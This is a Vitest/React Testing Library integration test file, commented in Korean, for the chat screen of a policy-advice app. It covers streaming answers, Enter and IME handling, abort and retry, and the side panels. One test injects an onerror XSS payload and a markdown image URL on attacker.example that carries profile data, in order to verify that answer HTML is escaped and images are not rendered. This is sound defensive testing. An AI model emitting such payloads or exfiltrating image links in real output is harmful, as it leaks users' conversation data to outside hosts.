// 채팅 화면 통합 테스트: 전송과 스트리밍 표시, 입력 키 처리, 중단·오류·재시도, 빠른 실행, 답변 HTML 차단
import { fireEvent, screen, waitFor, within } from '@testing-library/react'
import { http, HttpResponse } from 'msw'
import { describe, expect, it } from 'vitest'
import { createSession } from '../../api/endpoints/sessions'
import { renderApp, server, setupMockApi } from '../../test/renderApp'

setupMockApi()

const CHAT_URL = 'http://localhost/api/sessions/:sessionId/chat'
// mock은 토큰을 30ms 간격으로 보내므로 답변 전체를 기다릴 때는 기본값(1초)보다 길게 잡는다
const STREAM_DONE = { timeout: 5000 }
const encoder = new TextEncoder()

function sseResponse(frames: string[]) {
  const stream = new ReadableStream<Uint8Array>({
    start(controller) {
      for (const frame of frames) controller.enqueue(encoder.encode(frame))
      controller.close()
    },
  })
  return new HttpResponse(stream, { headers: { 'Content-Type': 'text/event-stream' } })
}

async function openChat() {
  const session = await createSession({
    profile: {
      region: '11680',
      maritalStatus: 'SINGLE',
      age: 24,
      annualIncome: 2400,
      education: 'COLLEGE_ENROLLED',
      major: 'ENGINEERING',
      employmentStatus: 'UNEMPLOYED',
      specialField: 'NONE',
    },
  })
  const rendered = renderApp(`/chat/${session.id}`)
  const input = await screen.findByRole('textbox', { name: '질문 입력' })
  return { ...rendered, session, input }
}

describe('채팅 화면', () => {
  it('Enter로 보내면 질문을 바로 보여 주고, 답변과 참조 정책 카드를 이어서 보여 준다', async () => {
    const { user, input } = await openChat()

    await user.type(input, '서울 월세 지원이 궁금해요{Enter}')

    const log = await screen.findByRole('log', { name: '대화 내용' })
    expect(within(log).getByText('서울 월세 지원이 궁금해요')).toBeInTheDocument()
    expect(input).toHaveValue('')
    expect(await within(log).findByText(/mock 응답/, {}, STREAM_DONE)).toBeInTheDocument()

    const cards = await within(log).findByRole('list', { name: '참조 정책' })
    expect(within(cards).getAllByRole('article').length).toBeGreaterThan(0)
    expect(within(cards).getAllByText(/^D-/).length).toBeGreaterThan(0)
    await waitFor(() => expect(screen.getByRole('button', { name: '보내기' })).toBeInTheDocument(), STREAM_DONE)
  })

  it('첫 질문의 답변을 받으면 "새 대화" 제목을 서버가 바꾼 제목으로 갱신한다', async () => {
    const { user, input } = await openChat()
    expect(screen.getByRole('heading', { level: 1 })).toHaveTextContent('새 대화')

    // mock 답변은 질문을 인용하므로 질문이 짧을수록 스트림이 짧다(커버리지 계측 중 시간 여유)
    await user.type(input, '  월세   지원  {Enter}')
    await waitFor(() => expect(screen.getByRole('button', { name: '보내기' })).toBeInTheDocument(), STREAM_DONE)

    // 서버(mock)는 첫 질문의 공백을 정리해 제목으로 쓴다. 상단 제목과 사이드바 목록이 함께 바뀐다
    await waitFor(() => expect(screen.getByRole('heading', { level: 1 })).toHaveTextContent(/^월세 지원$/))
    expect(screen.getAllByRole('link', { name: /월세 지원/ }).length).toBeGreaterThan(0)
    // 답변 전체 스트리밍(30ms 간격) + 제목 재조회까지 기다려 커버리지 계측 중에는 기본 5초를 넘을 수 있다
  }, 10_000)

  it('Shift+Enter는 줄을 바꾸고 보내지 않는다', async () => {
    const { user, input } = await openChat()

    await user.type(input, '첫 줄{Shift>}{Enter}{/Shift}둘째 줄')

    expect(input).toHaveValue('첫 줄\n둘째 줄')
    expect(screen.getByRole('log', { name: '대화 내용' })).toBeEmptyDOMElement()
  })

  it('한글 조합 중에 누른 Enter로는 보내지 않는다', async () => {
    const { user, input } = await openChat()
    await user.type(input, '안녕')

    fireEvent.keyDown(input, { key: 'Enter', isComposing: true })

    expect(input).toHaveValue('안녕')
    expect(screen.getByRole('log', { name: '대화 내용' })).toBeEmptyDOMElement()
  })

  it('Safari처럼 조합 확정 Enter가 keyCode 229로 와도 보내지 않는다', async () => {
    const { user, input } = await openChat()
    await user.type(input, '안녕')

    fireEvent.keyDown(input, { key: 'Enter', keyCode: 229 })

    expect(input).toHaveValue('안녕')
  })

  it('보내기를 더블클릭해도 두 번째 클릭으로 답변이 중단되지 않는다', async () => {
    const { user, input } = await openChat()
    await user.type(input, '더블클릭 질문{Enter}')

    // 더블클릭의 두 번째 클릭은 같은 자리에 나타난 중단 버튼에 detail=2로 들어온다
    fireEvent.click(await screen.findByRole('button', { name: '답변 중단' }), { detail: 2 })

    expect(await screen.findByText(/mock 응답/, {}, STREAM_DONE)).toBeInTheDocument()
  })

  it('답변 중에는 중단 버튼이 보이고, 누르면 받던 답변을 버리고 다시 보낼 수 있다', async () => {
    const { user, input } = await openChat()
    await user.type(input, '중단할 질문{Enter}')

    await user.click(await screen.findByRole('button', { name: '답변 중단' }))

    expect(await screen.findByRole('button', { name: '보내기' })).toBeInTheDocument()
    expect(screen.queryByText('답변을 준비하고 있어요…')).not.toBeInTheDocument()
    expect(screen.queryByText(/mock 응답/)).not.toBeInTheDocument()
  })

  it('답변 중 오류가 나면 안내와 다시 시도 버튼을 보여 주고, 다시 시도하면 답변을 받는다', async () => {
    server.use(
      http.post(
        CHAT_URL,
        () =>
          sseResponse([
            `event: error\ndata: ${JSON.stringify({ code: 'RAG_UPSTREAM_ERROR', message: '답변 생성 중 오류가 발생했습니다.' })}\n\n`,
          ]),
        { once: true },
      ),
    )
    const { user, input } = await openChat()
    await user.type(input, '실패할 질문{Enter}')

    const alert = await screen.findByRole('alert')
    expect(alert).toHaveTextContent('답변 생성 중 오류가 발생했습니다.')

    await user.click(within(alert).getByRole('button', { name: '다시 시도' }))

    expect(await screen.findByText(/mock 응답/, {}, STREAM_DONE)).toBeInTheDocument()
    // 질문 말풍선은 다시 붙이지 않는다(첫 질문이라 상단 제목·사이드바에도 같은 글자가 생기므로 대화 영역만 센다)
    const log = screen.getByRole('log', { name: '대화 내용' })
    expect(within(log).getAllByText('실패할 질문')).toHaveLength(1)
    expect(screen.queryByRole('alert')).not.toBeInTheDocument()
  })

  it('답변에 섞인 HTML은 글자로 보여 주고, 마크다운 이미지는 렌더링하지 않는다', async () => {
    // 마크다운 이미지는 클릭 없이 외부로 요청되므로 대화 내용 유출 통로가 될 수 있다
    const html = '<img src=x onerror="alert(1)"> ![추적](https://attacker.example/p.png?d=profile)'
    server.use(
      http.post(CHAT_URL, () =>
        sseResponse([
          `event: token\ndata: ${JSON.stringify(`안내 ${html}`)}\n\n`,
          `event: done\ndata: ${JSON.stringify({ messageId: 'msg-html' })}\n\n`,
        ]),
      ),
    )
    const { user, input } = await openChat()
    await user.type(input, '질문{Enter}')

    const log = await screen.findByRole('log', { name: '대화 내용' })
    await within(log).findByText(/안내/)
    expect(log.querySelector('img')).toBeNull()
  })

  it('추천 정책을 누르면 세션 조건에 맞는 정책 카드를 패널에 보여 준다', async () => {
    const { user } = await openChat()

    await user.click(screen.getByRole('button', { name: '추천 정책' }))

    const panel = await screen.findByRole('region', { name: '추천 정책' })
    expect((await within(panel).findAllByRole('article')).length).toBeGreaterThan(0)

    await user.click(within(panel).getByRole('button', { name: '추천 정책 닫기' }))
    expect(screen.queryByRole('region', { name: '추천 정책' })).not.toBeInTheDocument()
  })

  it('대화 요약은 메시지가 생긴 뒤에 쓸 수 있고, 요약 결과를 패널에 보여 준다', async () => {
    // 기본 mock은 600ms 늦게 답한다. MSW 3의 소켓 단위 가로채기는 Node(undici) keep-alive 연결에서 오래 붙잡힌
    // 요청을 실제 네트워크로 흘려보내는 경우가 있어(브라우저 Service Worker와는 무관) 이 테스트에서는 바로 답한다
    server.use(
      http.post('http://localhost/api/sessions/:sessionId/summary', () =>
        HttpResponse.json({ summary: '주거 분야 상담 요약입니다. (mock 요약)' }),
      ),
    )
    const { user, input } = await openChat()
    const summaryButton = screen.getByRole('button', { name: '대화 요약' })
    expect(summaryButton).toBeDisabled()

    await user.type(input, '요약할 질문{Enter}')
    await screen.findByRole('button', { name: '보내기' }, STREAM_DONE)
    await user.click(summaryButton)

    const panel = await screen.findByRole('region', { name: '대화 요약' })
    expect(await within(panel).findByText(/mock 요약/, {}, { timeout: 3000 })).toBeInTheDocument()
  })
})
